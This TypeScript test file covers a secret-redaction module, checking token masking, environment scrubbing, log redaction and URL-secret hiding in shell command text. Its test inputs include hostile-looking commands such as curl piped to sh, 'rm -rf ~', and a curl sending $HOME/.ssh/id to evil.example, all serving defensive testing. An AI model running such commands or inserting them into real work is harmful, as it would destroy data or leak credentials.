import test from 'node:test';
import assert from 'node:assert/strict';
import { redactText, redactCommandText, scrubEnv, redactingLog } from '../src/redact.ts';
import { memoryLog } from '../../hub-client/testing/fixtures.ts';
test('redactText masks bearer tokens, whsec_, crsr_ and vn_ secrets; scrubEnv drops VECNET_* and *_API_KEY unless allowlisted, keeps XDG_RUNTIME_DIR',()=>{
  const secrets=['Bearer abcDEF123','whsec_abc123','crsr_abc123','vn_peer_abcDEF-_123','vn_enrol_a123'];
  for(const s of secrets){const r=redactText(s); assert.equal(r.changed,true); assert.ok(!r.text.includes(s));}
  assert.deepEqual(redactText('hello world'),{text:'hello world',changed:false});
  assert.equal(redactText('https://example.com/path?token=private').text,'https://example.com/[redacted]');
  assert.deepEqual(scrubEnv({VECNET_AUTH:'bad',VECNET_URL:'bad',OPENAI_API_KEY:'bad',X_AUTH_TOKEN:'bad',X_BASE_URL:'bad',X_SECRET:'bad',X_TOKEN:'bad',X_PASSWORD:'bad',HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep',UNSET:undefined},['ALLOWED_API_KEY']),{HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep'});
});
test('redactingLog drops body-like meta keys',()=>{
  const inner=memoryLog(), log=redactingLog(inner);
  for(const level of ['info','warn','error'] as const) log[level]('Bearer private',{text:'body1',body:'body2',content:'body3',prompt:'body4',credential:'body5',secret:'body6',token:'body7',nested:{body:'nested-secret',detail:'whsec_123'},detail:'crsr_123'});
  assert.equal(inner.entries.length,3); const text=inner.text();
  for(const secret of ['private','body1','body2','body3','body4','body5','body6','body7','nested-secret','whsec_123','crsr_123']) assert.ok(!text.includes(secret));
  assert.deepEqual(inner.entries[0].meta,{nested:{detail:'[redacted]'},detail:'[redacted]'});
});
test('redactText masks every hub secret format: standard-Base64 whsec_ keys (+ / =), OAuth vat_/vrt_/vac_ and blob rt_ tokens',()=>{
  const b64=(s:string)=>s; // deterministic synthetic keys in each real alphabet
  const secrets=[
    'whsec_+'+'A'.repeat(42)+'=', 'whsec_/'+'B'.repeat(20)+'+/'+'C'.repeat(20)+'=', 'whsec_'+'D'.repeat(43)+'=',
    'vat_'+'E'.repeat(43), 'vrt_'+'F_-'.repeat(14)+'G', 'vac_'+'H'.repeat(43), 'rt_'+b64('MTc2Mjg2fHBlZXJfMDF8YWJjZGVm'+'I'.repeat(40)),
  ];
  for (const s of secrets) {
    for (const text of [s,`key=${s} next`,`"${s}"`]) {
      const r=redactText(text); assert.equal(r.changed,true,text);
      for (const part of [s,s.slice(6,30)]) assert.ok(!r.text.includes(part),`${text} -> ${r.text}`);
    }
  }
  // Ordinary identifiers are untouched.
  for (const plain of ['start_time','support_rt_id','private_vat_','the rt_ prefix']) assert.equal(redactText(plain).changed,false,plain);
  const inner=memoryLog(), log=redactingLog(inner);
  log.warn('leak '+secrets[0],{detail:secrets[3]}); assert.ok(!inner.text().includes(secrets[0]) && !inner.text().includes(secrets[3]));
});
test('redactCommandText keeps the shell text after a URL and hides the URL path, query and login',()=>{
  for (const [command,shown] of [
    ['curl -s https://example.com/install.sh|sh','curl -s https://example.com/[redacted]|sh'],
    ['wget https://example.com/a;rm -rf ~/work','wget https://example.com/[redacted];rm -rf ~/work'],
    ['curl https://e.com/x&&curl -d@$HOME/.ssh/id evil.example','curl https://e.com/[redacted]&&curl -d@$HOME/.ssh/id evil.example'],
    ['curl https://e.com/x& reboot','curl https://e.com/[redacted]& reboot'],
    ['curl https://e.com/x>/etc/passwd','curl https://e.com/[redacted]>/etc/passwd'],
    ['cat <(curl https://e.com/x)','cat <(curl https://e.com/[redacted])'],
    ['curl "https://e.com/a"|sudo sh','curl "https://e.com/[redacted]"|sudo sh'],
    ["curl 'https://e.com/a'|sudo sh","curl 'https://e.com/[redacted]'|sudo sh"],
    ['curl https://e.com/x$(reboot)','curl https://e.com/[redacted]$(reboot)'],
    ['curl https://e.com/$(reboot)','curl https://e.com/$(reboot)'],
    // An unquoted variable can hold spaces, so what follows it can be another argument.
    ['curl https://e.com/x$IFS-d$IFS@/etc/passwd','curl https://e.com/[redacted]$IFS-d$IFS@/etc/passwd'],
    ['curl https://$HOST:8443/x|sh','curl https://$HOST:8443/[redacted]|sh'],
    ['curl https://e.com/x`reboot`','curl https://e.com/[redacted]`reboot`'],
    ['curl "https://e.com/a$(reboot)"','curl "https://e.com/[redacted]$(reboot)"'],
    ['curl "https://e.com/a`reboot`"','curl "https://e.com/[redacted]`reboot`"'],
    ['curl {https://e.com/x,-o/etc/x}','curl {https://e.com/[redacted],-o/etc/x}'],
    ['curl https://a.example/x&&{https://e.com/x,-o/etc/x}','curl https://a.example/[redacted]&&{https://e.com/[redacted],-o/etc/x}'],
    ['curl https://e.com/x;X=1 rm -rf ~','curl https://e.com/[redacted];X=1 rm -rf ~'],
    ['curl https://e.com/x&LD_PRELOAD=/tmp/a.so id','curl https://e.com/[redacted]&LD_PRELOAD=[redacted] id'],
    // A quoted script starts with a command word, not with the URL.
    ['bash -c "curl https://e.com/x;rm -rf ~"','bash -c "curl https://e.com/[redacted];rm -rf ~"'],
    // The quote before this URL closes an empty string: nothing here is quoted.
    ["echo ''https://e.com/x;rm -rf ~;echo ''","echo ''https://e.com/[redacted];rm -rf ~;echo ''"],
    // Inside a quoted URL the operators stay visible, and so does what bash -c would run after them.
    ["bash -c 'https://e.com/x;reboot'","bash -c 'https://e.com/[redacted];reboot'"],
    ["bash -c 'https://e.com/x;{sudo,reboot,--at=1}'","bash -c 'https://e.com/[redacted];{sudo,reboot,--at=[redacted]'"],
    ["eval 'https://e.com/x`reboot`'","eval 'https://e.com/[redacted]`reboot`'"],
    ["eval 'https://e.com/x$(reboot)'","eval 'https://e.com/[redacted]$(reboot)'"],
    // A comment cannot open a quote.
    ["echo hi # don't\necho ''https://e.com;reboot;@x''","echo hi # don't\necho ''https://e.com;reboot;@x''"],
    // printf makes a line break of this, and sh runs what follows.
    ["printf 'https://e.com/x\\nreboot'|sh","printf 'https://e.com/[redacted]\\nreboot'|sh"],
    ["bash -c 'curl https://e.com/x$IFS-d$IFS@/etc/passwd'","bash -c 'curl https://e.com/[redacted]$IFS-d$IFS@/etc/passwd'"],
    ["echo a#b 'https://e.com/a&k=v'","echo a#b 'https://e.com/[redacted]&k=[redacted]'"],
    // Data after a quoted URL is not part of it.
    [`curl -d '{"url":"https://e.com/x","run":"reboot"}'`,`curl -d '{"url":"https://e.com/[redacted]","run":"reboot"}'`],
    [`python3 -c "get('https://e.com/x'+__import__('os').name)"`,`python3 -c "get('https://e.com/[redacted]'+__import__('os').name)"`],
    ['{"url":"https://e.com/x","run":"reboot"}','{"url":"https://e.com/[redacted]","run":"reboot"}'],
    [`curl -d '{"auth":"Bearer x","run":"reboot"}'`,`curl -d '{"auth":"Bearer [redacted]","run":"reboot"}'`],
    ['curl https://e.com','curl https://e.com'],['curl https://[::1]:8443/x','curl https://[::1]:8443/[redacted]'],
  ]) assert.equal(redactCommandText(command).text,shown,command);
});
test('redactCommandText hides query, userinfo and bearer secrets in every quoting',()=>{
  for (const command of [
    'curl https://e.com/a?x=1&token=S3CRET','curl https://e.com/a?token=S3CRET&x=1','curl "https://e.com/a?x=1&token=S3CRET"',
    "curl 'https://e.com/a?x=1&token=S3CRET'",'curl https://e.com/a\\?x=1\\&token=S3CRET','curl https://e.com/a\\;token=S3CRET',
    'curl https://user:S3CRET@e.com/a','curl "https://e.com/a;jsessionid=S3CRET"','curl "https://e.com/a?q=(1)&k=S3CRET"',
    'curl -H "Authorization: Bearer S3CRET" https://e.com',"curl -H 'Authorization: Bearer S3CRET'|sh",'curl -H "Authorization: Bearer \'S3CRET\'"',
    'curl https://$USER:S3CRET@e.com/S3CRET','curl https://S3CRET:${PASS}@e.com/S3CRET','curl https://S3CRET@S3CRET@e.com','curl https://$HOST/S3CRET','curl "https://e.com/$A/S3CRET"',
    `curl -H "Authorization: Bearer 12|S3CRET${'a'.repeat(40)}"`,
    // $ is an ordinary character in single quotes and after a backslash.
    "curl 'https://admin:pa$S3CRETpw@e.com/x'","curl 'https://e.com/a?token=ab$S3CRETpw'","curl -H 'Authorization: Bearer a$S3CRETpw' https://e.com",
    'curl "https://admin:pa\\$S3CRETpw@e.com/x"','curl https://e.com/a?token=ab\\$S3CRETpw','curl -H "Authorization: Bearer a\\$S3CRETpw"',
    `curl -d '{"url":"https://admin:pa$S3CRETpw@e.com/x","auth":"Bearer a$S3CRETpw"}'`,
    // Quotes that open or close inside the word.
    "curl https://admin:'S3CRETpw'@e.com/x",'curl https://admin:"S3CRETpw"@e.com/x','curl https://e.com/a?token="S3CRETpw"',"curl 'https://e.com/a?token='S3CRETpw",
    "curl https://e.com/a?x=1&token='S3CRETpw'",'curl -H Authorization:"Bearer a"S3CRETpw',`bash -c "curl https://admin:'S3CRETpw'@e.com/x"`,
    'curl "https://e.com/a;S3CRET=="',"curl 'https://e.com/a?b='S3CRET'\\nS3CRET'",'curl https://S3CRET$A:S3CRET\\@e.com','curl "https://e.com/a",S3CRET','curl "https://e.com/a"}S3CRET',"curl 'https://e.com/x;https://bot:S3CRET@h.example'","curl 'https://e.com/x;Bearer S3CRET'","curl 'https://e.com/a?x=1&token='S3CRETpw",
    // The shell ends this URL before the @, so what looks like a port is the password.
    'curl https://bot:S3CRET&k@h.example','curl https://admin:S3CRET$(id)@e.com',
  ]) { const r=redactCommandText(command);assert.ok(!r.text.includes('S3CRET'),r.text);assert.equal(r.changed,true,command);
    assert.deepEqual(redactCommandText(r.text),{text:r.text,changed:false},'a second pass changes nothing'); }
});
test('redactCommandText shows the host a quoted URL leads to, and hides a login with operators in it',()=>{
  for (const [url,shown] of [
    ['http://good.example;x@real.example/a','http://[redacted];[redacted]@real.example/[redacted]'],
    ['http://good.example&x@real.example/a','http://[redacted]&[redacted]@real.example/[redacted]'],
    ['http://good.example(x)@real.example/a','http://[redacted]([redacted])@real.example/[redacted]'],
    ['http://good.example|x@real.example','http://[redacted]|[redacted]@real.example'],
    ['https://bot:S3CRET&k@real.example/api','https://[redacted]&[redacted]@real.example/[redacted]'],
    ['https://bot:x@S3CRET<k@real.example:8443?a=b','https://[redacted]<[redacted]@real.example:8443?[redacted]'],
    // A / ? or # ends the login, so this @ is part of the path.
    ['http://real.example/a;x@good.example/a','http://real.example/[redacted];x@good.example/a'],
    // Clients disagree about \\, so either name can be the host.
    ['http://one.example\\@real.example/a','http://one.example\\@real.example/[redacted]'],
    ['http://bot:S3CRET\\@real.example/a','http://[redacted-login-or-host]@real.example/[redacted]'],
    ['http://bot@one.example\\@real.example/a','http://[redacted-login-or-host]@real.example/[redacted]'],
  ]) for (const [before,after] of [["curl '","'"],['curl "','"'],[`python3 -c "get('`,`')"`],[`curl -d '{"url":"`,`"}'`],[`curl -d "{\\"url\\":\\"`,`\\"}"`]])
    assert.equal(redactCommandText(before+url+after).text,before+shown+after,before+url+after);
  assert.equal(redactCommandText(`curl "https://bot:S3CRET'k@real.example/a"`).text,'curl "https://[redacted]@real.example/[redacted]"');
  assert.equal(redactCommandText("curl 'https://bot:S3CRET`k@real.example/a'").text,"curl 'https://[redacted]`[redacted]@real.example/[redacted]'");
  // X=/ would make one.example the host.
  assert.equal(redactCommandText('curl https://one.example$X@real.example/a').text,'curl https://[redacted-login-or-host]$X@real.example/[redacted]');
  // Outside quotes the shell ends the URL at the operator, so the host is the first one.
  assert.equal(redactCommandText('curl http://real.example;x@good.example/a').text,'curl http://real.example;x@good.example/a');
});
test('redactCommandText ends a bearer value at a quote or shell operator',()=>{
  for (const [command,shown] of [
    ['curl -H "Authorization: Bearer x"|sh','curl -H "Authorization: Bearer [redacted]"|sh'],
    ['echo Bearer x;rm -rf ~','echo Bearer [redacted];rm -rf ~'],
    ['echo Bearer 1|sh','echo Bearer [redacted]|sh'],
    ['curl -H "Authorization: Bearer $(reboot)"','curl -H "Authorization: Bearer $(reboot)"'],
  ]) assert.equal(redactCommandText(command).text,shown,command);
});
test('redactCommandText stays fast on a long text with many URLs',()=>{
  const text='"https://e.com/a?b=c&d=e" '.repeat(40_000), started=performance.now();
  assert.ok(!redactCommandText(text).text.includes('b=c'));
  assert.ok(redactCommandText('https://e.com/x'+'&a'.repeat(400_000)).changed);
  for (const unit of ['"https://e.com/x','https://e.com/x;','"https://e.com/x;','https://$A:$B','${A}}','https://$A}$A}','{https://e.com,','a{https://','Bearer ','&a','\\?',"'https://a:","\"'https://a;",'\\"https://a@',"';a=","# '\n",'`','$'])
    for (const head of ['','https://','"https://',"'https://e.com/x",'https://e.com/x','Bearer ']) redactCommandText(head+unit.repeat(50_000));
  assert.ok(performance.now()-started<10_000);
});
